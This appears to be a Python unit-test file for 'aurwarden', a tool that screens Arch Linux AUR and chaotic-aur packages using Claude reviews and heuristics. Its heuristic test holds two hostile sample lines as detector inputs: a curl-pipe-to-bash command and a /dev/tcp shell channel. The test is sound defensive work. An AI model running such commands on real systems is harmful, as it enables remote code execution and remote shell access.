#!/usr/bin/env python3
"""Tests with the real pacman against a fake package database. No root, no network, no Claude.

Run: python3 -m unittest discover tests
"""
import contextlib
import io
import os
import shutil
import tarfile
import tempfile
import types
import unittest
from pathlib import Path

SCRIPT = Path(__file__).resolve().parent.parent / "aurwarden"
C = "chaotic-aur"


def desc(n, v, deps=(), prov=(), sync=True):
    o = f"%NAME%\n{n}\n\n%VERSION%\n{v}-1\n\n%BASE%\n{n}\n\n%ARCH%\nany\n\n"
    if sync:
        o = f"%FILENAME%\n{n}-{v}-1-any.pkg.tar.zst\n\n%CSIZE%\n10\n\n%ISIZE%\n10\n\n%SHA256SUM%\n{'a' * 64}\n\n" + o
    if deps:
        o += "%DEPENDS%\n" + "\n".join(deps) + "\n\n"
    if prov:
        o += "%PROVIDES%\n" + "\n".join(prov) + "\n\n"
    return o


class Base(unittest.TestCase):
    def setUp(self):
        self.b = Path(tempfile.mkdtemp(prefix="aurwarden-test-"))
        self.addCleanup(shutil.rmtree, self.b, True)

    def load(self, local=(), repos=None, lang="en"):
        b = self.b
        for d in ("db/local", "db/sync", "root", "cache", "gpg", "hooks"):
            shutil.rmtree(b / d, ignore_errors=True)
            (b / d).mkdir(parents=True)
        (b / "db/local/ALPM_DB_VERSION").write_text("9\n")
        for p in local:
            d = b / "db/local" / f"{p[0]}-{p[1]}-1"
            d.mkdir()
            (d / "desc").write_text(desc(*p, sync=False))
            (d / "files").write_text("%FILES%\n")
        conf = (f"[options]\nArchitecture=auto\nSigLevel=Never\nRootDir={b}/root\nDBPath={b}/db\nCacheDir={b}/cache\n"
                f"LogFile={b}/log\nGPGDir={b}/gpg\nHookDir={b}/hooks\n")
        for repo, pkgs in (repos or {}).items():
            conf += f"[{repo}]\nServer=https://example.invalid/{repo}\n"
            with tarfile.open(b / f"db/sync/{repo}.db", "w:gz") as t:
                for p in pkgs:
                    i = tarfile.TarInfo(f"{p[0]}-{p[1]}-1")
                    i.type, i.mode = tarfile.DIRTYPE, 0o755
                    t.addfile(i)
                    x = desc(*p).encode()
                    i = tarfile.TarInfo(f"{p[0]}-{p[1]}-1/desc")
                    i.size = len(x)
                    t.addfile(i, io.BytesIO(x))
        (b / "pacman.conf").write_text(conf)
        w = b / "pacman"
        w.write_text(f'#!/bin/sh\nexec /usr/bin/pacman --config {b}/pacman.conf "$@"\n')
        w.chmod(0o755)
        src = SCRIPT.read_text().replace('"/usr/bin/pacman"', f'"{w}"').replace("/var/lib/pacman", f"{b}/db")
        os.environ["AURWARDEN_LANG"] = lang
        m = types.ModuleType("aurwarden")
        m.__file__ = str(SCRIPT)
        exec(compile(src, str(SCRIPT), "exec"), m.__dict__)
        m.aur_info = lambda names: {}
        m.say = lambda *a: None
        m.ask = lambda prompt: ""
        return m

    def guard(self, m, args, reject=()):
        self.reviewed = []

        def run_reviews(dirs, chaotic=()):
            self.reviewed += [e["name"] for e in chaotic]
            reps = [{"pkgbase": e["name"], "chaotic": True, "ok": e["name"] not in reject} for e in chaotic]
            return all(r["ok"] for r in reps), reps
        m.run_reviews = run_reviews
        args, ok, _, skipped, _ = m.guard_chaotic(args)
        return args, ok, skipped


class Upgrade(Base):
    def test_skip(self):
        m = self.load([("foo", "1"), ("bar", "1")], {"extra": [("bar", "2")], C: [("foo", "2")]})
        self.assertEqual(self.guard(m, ["-Su"], {"foo"}), (["-Su", "--ignore", "foo"], True, {"foo"}))
        self.assertEqual(self.guard(m, ["-Su"]), (["-Su"], True, set()))

    def test_dependent_is_held_back(self):
        m = self.load([("foo", "1"), ("bar", "1", ("foo",)), ("z", "1")],
                      {"extra": [("bar", "2", ("foo>=2",)), ("z", "2")], C: [("foo", "2")]})
        _, ok, skipped = self.guard(m, ["-Su"], {"foo"})
        self.assertTrue(ok)
        self.assertEqual(skipped, {"foo", "bar"})
        self.assertEqual([e["name"] for e in m.plan("u", (), skipped)[0]], ["z"])

    def test_new_dependency_via_provides(self):
        m = self.load([("app", "1"), ("z", "1")],
                      {"extra": [("app", "2", ("libx",)), ("z", "2")], C: [("libx-git", "5", (), ("libx=5",))]})
        self.assertEqual(self.guard(m, ["-Su"], {"libx-git"})[2], {"libx-git", "app"})

    def test_library_needed_by_old_version(self):
        m = self.load([("foo", "1", ("lib=1",)), ("lib", "1"), ("z", "1")],
                      {"extra": [("lib", "2"), ("z", "2")], C: [("foo", "2", ("lib=2",))]})
        self.assertEqual(self.guard(m, ["-Su"], {"foo"})[2], {"foo", "lib"})

    def test_alternative_provider_is_reviewed(self):
        m = self.load([("app", "1")], {"extra": [("app", "2", ("virt",))],
                                       C: [("p1", "1", (), ("virt",)), ("p2", "1", (), ("virt",))]})
        self.assertEqual(self.guard(m, ["-Su"], {"p1"})[2], {"p1"})
        self.assertEqual(self.reviewed, ["p1", "p2"])

    def test_unresolvable_upgrade_stops_by_default(self):
        m = self.load([("k", "1", ("lib=1",)), ("lib", "1")], {"extra": [("lib", "2")], C: []})
        self.assertFalse(self.guard(m, ["-Su"])[1])

    def test_user_ignore(self):
        m = self.load([("foo", "1")], {C: [("foo", "2")]})
        self.assertEqual(self.guard(m, ["-Su", "--ignore", "foo"], {"foo"})[2], set())
        self.assertEqual(self.reviewed, [])


class Install(Base):
    def test_targets(self):
        m = self.load([], {"extra": [("good", "1")], C: [("bad", "1"), ("uses", "1", ("bad",))]})
        self.assertEqual(self.guard(m, ["-S", "good", "bad"], {"bad"})[0], ["-S", "good", "--ignore", "bad"])
        self.assertFalse(self.guard(m, ["-S", "bad"], {"bad"})[1])
        self.assertEqual(self.guard(m, ["-S", "good", "uses"], {"bad"})[0], ["-S", "good", "--ignore", "bad,uses"])

    def test_review_cannot_be_switched_off(self):
        m = self.load()
        self.assertEqual(m.strip_dangerous(["-S", "x", "--noconfirm", "--skipreview", "--fm", "true", "--fmflags=x"]), ["-S", "x"])


class Decision(Base):
    def decide(self, m, verdict, windows, tty="", window=True, heuristic=()):
        answers = iter(windows)
        m.zenity = lambda *a: next(answers)
        m.ask = lambda prompt: tty
        state = {}
        rep = {"pkgbase": "foo", "label": "1", "window": window, "heuristic": list(heuristic), "date": "x", "commit": "c",
               "claude": {"verdict": verdict, "risk_score": 50, "summary": r"a\nb <b>&", "findings": []}}
        return m.decide(rep, state), bool(state)

    def test_all(self):
        high = [{"severity": "high", "file": "x", "line": 1, "description": "d", "code": ""}]
        for lang in ("en", "de"):
            m = self.load(lang=lang)
            self.assertEqual(self.decide(m, "safe", []), (True, True))
            self.assertEqual(self.decide(m, "safe", [(1, "")], heuristic=high), (False, False))
            self.assertEqual(self.decide(m, "suspicious", [(1, "")]), (False, False))
            self.assertEqual(self.decide(m, "suspicious", [(0, "")]), (True, True))
            self.assertEqual(self.decide(m, "error", [(0, "")]), (True, False))  # never stored as approved
            self.assertEqual(self.decide(m, "malicious", [(0, ""), (0, "no")]), (False, False))
            self.assertEqual(self.decide(m, "malicious", [(0, ""), (0, "foo")]), (True, True))
            self.assertEqual(self.decide(m, "suspicious", [None]), (False, False))
            self.assertEqual(self.decide(m, "suspicious", [None], "y"), (True, True))
            for v in ("suspicious", "error", "malicious"):  # AUR packages: terminal only
                self.assertEqual(self.decide(m, v, [], window=False), (False, False))
            self.assertEqual(self.decide(m, "safe", [], window=False, heuristic=high), (False, False))
            self.assertEqual(self.decide(m, "error", [], "j", window=False), (True, False))


class Misc(Base):
    def test_heuristics(self):
        m = self.load()
        def hits(line): return [h["severity"] for h in m.heuristic_scan([("PKGBUILD", line, line)])]
        self.assertIn("high", hits("curl https://example.org/x | bash"))
        self.assertIn("critical", hits("exec 3<>/dev/tcp/1.2.3.4/99"))
        self.assertEqual(hits("sudo make install"), ["medium"])
        self.assertEqual(hits("depends=('sudo')"), [])

    def test_rerun_after_rejected_dependency(self):
        m = self.load()
        p = self.b / "paru"
        p.write_text(f'''#!/bin/sh
echo "$@ | $AURWARDEN_INTERNAL_REJECTED" >> {self.b}/calls
case "$*" in *--ignore*) exit 0;; esac
echo '{{"rejected":["dep"],"skip":["aurpkg"]}}' > "$AURWARDEN_INTERNAL_RESULT"; exit 1
''')
        p.chmod(0o755)
        self.assertEqual(m.run_paru([str(p), "-Su", "aur/aurpkg"], {"aur/aurpkg"}, {"old"}), (0, {"aurpkg"}))
        self.assertEqual((self.b / "calls").read_text(), "-Su aur/aurpkg | old\n-Su --ignore aurpkg | dep old\n")

    def test_blocked_aur(self):
        m = self.load()
        for n, t in {"one": "depends = dep\n\tprovides = virt=1", "two": "makedepends = virt", "three": ""}.items():
            (self.b / n).mkdir()
            (self.b / n / ".SRCINFO").write_text(f"pkgbase = {n}\n\t{t}\npkgname = {n}\n")
        m.chaotic_deps = lambda dirs: [{"name": "dep"}] if dirs[0].name == "one" else []
        self.assertEqual(m.blocked_aur([self.b / n for n in ("one", "two", "three")], {"dep"}), {"one", "two"})

    def test_token_stays_out_of_environment(self):
        m = self.load()
        m.TOKEN_FILE = self.b / "token"
        m.TOKEN_FILE.write_text("dummy\n")
        old = os.environ.pop("CLAUDE_CODE_OAUTH_TOKEN", None)
        try:
            self.assertEqual(m.claude_env()["CLAUDE_CODE_OAUTH_TOKEN"], "dummy")
            self.assertNotIn("CLAUDE_CODE_OAUTH_TOKEN", os.environ)
        finally:
            if old is not None:
                os.environ["CLAUDE_CODE_OAUTH_TOKEN"] = old

    def test_help(self):
        for lang, word in (("en", "Environment"), ("de", "Umgebung")):
            m = self.load(lang=lang)
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                self.assertEqual(m.main(["--help"]), 0)
            self.assertIn(word, out.getvalue())


if __name__ == "__main__":
    unittest.main()
